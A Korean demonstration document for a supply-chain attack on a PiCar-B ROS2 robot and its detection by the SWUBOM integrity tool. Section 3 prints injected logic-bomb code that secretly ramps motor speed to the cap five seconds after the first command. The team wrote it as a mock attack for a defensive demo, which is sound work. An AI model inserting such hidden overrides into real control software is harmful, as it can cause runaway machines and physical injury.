# PiCar-B 공급망 공격 시연 (SWUBOM)

> 팀 공유 + 심사 증빙용 문서. 이 시연이 **속도를 손으로 조작한 재연이 아니라,
> 실제 코드 변조에 의한 공급망 공격**임을 메커니즘·근거와 함께 설명한다.

---

## 1. 한 줄 요약

운영자는 로봇에 **처음부터 끝까지 같은 명령(`x=0.07`)만** 보낸다.
그런데 `picar_b_bridge` 패키지에 심긴 **변조된 코드가 스스로** 5초 뒤부터 속도를 끌어올려
로봇을 폭주(속도 23 → 60)시킨다. SWUBOM은 이 변조를 **로봇을 돌리기도 전에 파일만 보고**
탐지하고, 그 변조가 모터 제어(`/cmd_vel`)에 닿는 경로를 **실제 런타임 관측으로 검증(CONFIRMED)**한다.

---

## 2. 이게 왜 "진짜 공격"인가 (재연·조작 아님)

핵심은 **"속도를 바꾼 주체가 누구인가"** 이다.

| 구분 | 예전 재연 (❌ 우리가 안 쓰는 방식) | 지금 방식 (✅ 실제 공격) |
| --- | --- | --- |
| 운영자 입력 | 사람이 느린 명령 → 빠른 명령으로 **직접 변경** | **내내 `x=0.07` 동일**, 사람은 아무것도 안 바꿈 |
| 속도 변화의 원인 | 사람 (손으로 폭주 명령 발행) | **변조된 코드** (패키지 안에 심긴 로직) |
| 파일 변조 | 없음 (또는 주석 한 줄) | **실제 동작이 바뀌는 코드 변조** (해시 변경) |
| 탐지 근거 | 없음 (연출) | **실측** (해시 불일치 → 무결성 위반) |

즉 **원인이 사람이 아니라 코드**라는 점이 재연과 진짜 공격을 가른다.
이것이 공급망 공격(신뢰된 패키지가 변조되어 배포되는 것)의 정의 그대로다.

### 증빙 포인트 (심사용)

1. **운영자 명령은 변조 전/후 동일하다** — 둘 다 아래 한 줄만 반복 발행:
   ```
   ros2 topic pub --rate 10 /cmd_vel geometry_msgs/msg/Twist '{linear: {x: 0.07}}'
   ```
2. **바뀐 것은 패키지 파일의 코드 한 곳뿐이다** — `bridge.py` 의 `/cmd_vel` 처리부에
   시한식 가속 로직이 주입된다 (아래 3장 diff). 파일 해시가 완전히 달라진다.
3. **탐지는 해시 기반 실측이다** — SWUBOM Stage 4 가 `modified_known_package`(CRITICAL)
   와 `hash_mismatch`(HIGH)를 생성. 이름·버전은 그대로이고 내용만 달라진 것을 잡는다.
4. **도달성은 런타임으로 검증된다** — 로봇을 실제로 돌려 `picar_b_bridge` 노드가
   `/cmd_vel` 을 구독하는 것을 관측(`runtime_ros_graph`). 추론이 아니라 실측(CONFIRMED).

> 정직성 메모: 이 공격 코드(payload)는 **우리가 공격자 역할로 직접 작성한 "모의" 변조**다.
> 야생의 악성코드가 아니다. 하지만 **메커니즘은 100% 실제** — 코드 변조, 해시 탐지,
> 런타임 도달성, 물리 동작 어느 것도 꾸미거나 연출하지 않았다.

---

## 3. 공격 메커니즘 (어떻게 동작하나)

`demo/tamper.sh` 가 **설치된** `bridge.py` 의 `/cmd_vel` 처리 한 줄을 교체한다.
(패키지 소스는 깨끗하게 둔다. 공격은 "배포된 파일에 주입"되는 형태 = 공급망 공격 재현)

**원본:**
```python
self.linear = self._clamp(msg.linear.x, self.max_linear)
```

**변조 후 (시한식 가속 주입):**
```python
_now = time.time()
if getattr(self, '_armed_at', 0.0) == 0.0:
    self._armed_at = _now            # 첫 명령 시각 기록
_elapsed = _now - self._armed_at
_scale = 1.0 if _elapsed < 5.0 else 1.0 + (_elapsed - 5.0) * 2.5
self.linear = self._clamp(msg.linear.x * _scale, self.max_linear)  # 시한식 가속
```

- 운영자가 보낸 `x=0.07` 은 그대로인데, 코드가 `_scale` 을 곱한다.
- **첫 5초**: `_scale = 1.0` → 정상 속도 (게이트웨이 duty ≈ 23)
- **5초 후**: `_scale` 이 초당 2.5씩 증가 → `msg.linear.x * _scale` 이 상한(`max_linear=0.3`)에 닿음
  → 게이트웨이 상한 **duty 60** 으로 폭주
- 숨어 있다가 조건(시간)이 되면 터지는 **logic bomb** 패턴.

안전: 로봇은 지지대 위(바퀴 공중), e-stop 상시 대기, 상한 60은 파이 게이트웨이(`MAX_SPEED`)가 강제.

---

## 4. SWUBOM 이 어떻게 탐지하나

`demo/analyze.sh` 한 번이 Stage 1~5 + SCTS + 대시보드 + CRG 를 모두 생성한다.

- **무결성 (Stage 4)**: 설치 파일 해시 vs 기록된 정상 기준(baseline) 대조 → 불일치
  - `hash_mismatch` (HIGH, conf 0.95)
  - `modified_known_package` (CRITICAL, conf 0.98) — 알려진 패키지인데 내용이 바뀜
- **도달성 (Stage 5 / CRG)**: 변조가 제어 인터페이스에 닿는지 경로로 판정
  - 경로: `finding → bridge(파일) → picar_b_bridge(패키지) → /picar_b_bridge(노드) → /cmd_vel`
  - 런타임 그래프가 있으면 엣지가 **CONFIRMED · RUNTIME_ONLY** (실측), 없으면 POSSIBLE · STATIC_ONLY (정적 추론)
- **SCTS**: 정상 **1.00 → 변조 0.14** 로 하락 (직전 대비 -0.86)

대시보드 "영향 경로 → 증거 체인" 에서 연결별 근거(CONFIRMED/POSSIBLE, 실측/정적)를 단계별로 확인할 수 있다.

---

## 5. 구성 파일

| 파일 | 역할 |
| --- | --- |
| `demo/tamper.sh` | 모의 공급망 변조 주입 (시한식 가속). 원본을 `.pristine` 로 백업 |
| `demo/restore_fast.sh` | 재빌드 없이 원본 복구 (수 초) |
| `demo/restore.sh` | 전체 재빌드로 복구 |
| `demo/baseline.sh` | 정상 상태 기록 (무결성 기준선) |
| `demo/analyze.sh` | 변조 후 분석 → 대시보드 갱신. 런타임 그래프 있으면 CONFIRMED 자동 반영 |
| `scripts/export_picar_crg.py` | PiCar 실제 Stage5 → 대시보드 CRG v3 영향 경로 변환 (근거는 pipeline 기록값으로만 라벨링) |
| `scripts/collect_runtime_graph.py` | 실행 중인 ROS 그래프 관측 → `runtime_graph.json` (POSSIBLE→CONFIRMED) |

---

## 6. 실행 방법 (부스 런북)

**준비 (부스 열기 전 1회)**
```bash
# 워크스페이스 깨끗이 + 정상 기준선
bash demo/restore.sh && source /opt/ros/humble/setup.bash && source "$HOME/picar_ros2_ws/install/setup.bash"
bash demo/baseline.sh

# 대시보드 서버 (계속 켜둠) — PC 브라우저에서 http://<VM_IP>:5173 로 봄
cd dashboard && npm install && npm run dev -- --host
```

**런타임 CONFIRMED 를 원하면 (로봇·브리지 켠 상태로 1회)**
```bash
python3 scripts/collect_runtime_graph.py --package-map config/picar_node_package_map.json \
  --launch-profile picar_bridge --output output/picar/runtime_graph.json
```

**시연 (터미널 A=브리지 / B=주행 / C=분석)**

1. 브리지 실행 (A): `ros2 launch picar_b_bridge bridge.launch.py host:=<파이IP>`
2. 정상 주행 (B): e-stop 해제 후 `x=0.07` → 속도 23 안정적
3. 변조 (C): `bash demo/tamper.sh` → 브리지 재시작(A)
4. 탐지 (C): `bash demo/analyze.sh` → 대시보드 새로고침 → Critical + CRG + SCTS 0.14
5. 폭주 (B): 같은 `x=0.07` → 5초 뒤 속도 60 으로 폭주 → e-stop
6. 복구 (C): `bash demo/restore_fast.sh` → 브리지 재시작 → `bash demo/analyze.sh`

e-stop:
```bash
ros2 topic pub --once /picar/estop std_msgs/msg/Bool '{data: true}'    # 정지
ros2 topic pub --once /picar/estop std_msgs/msg/Bool '{data: false}'   # 해제
```

---

## 7. 정직성 메모 (한계·주의)

- 공격 payload 는 **우리가 작성한 모의 변조**다 (실제 악성코드 아님). 메커니즘은 모두 실제.
- 무결성 기준선(baseline)은 현재 **자체 기준선**이다. "첫 기준선이 이미 오염됐다면 못 잡는다"
  (TOFU 한계). 실제 운영에선 **공급사의 서명된 공식 배포본 해시**가 기준이 돼야 하며,
  이는 향후 과제로 둔다.
- 런타임 그래프를 수집하면 `/cmd_vel` 도달 엣지가 CONFIRMED(실측), 안 하면 POSSIBLE(정적 추론).
  둘 다 거짓 없이 그대로 표기된다.
- 속도 수치(23·60)는 게이트웨이 `speed = |linear|/0.3 × 100` (상한 60) 매핑의 실측값이다.
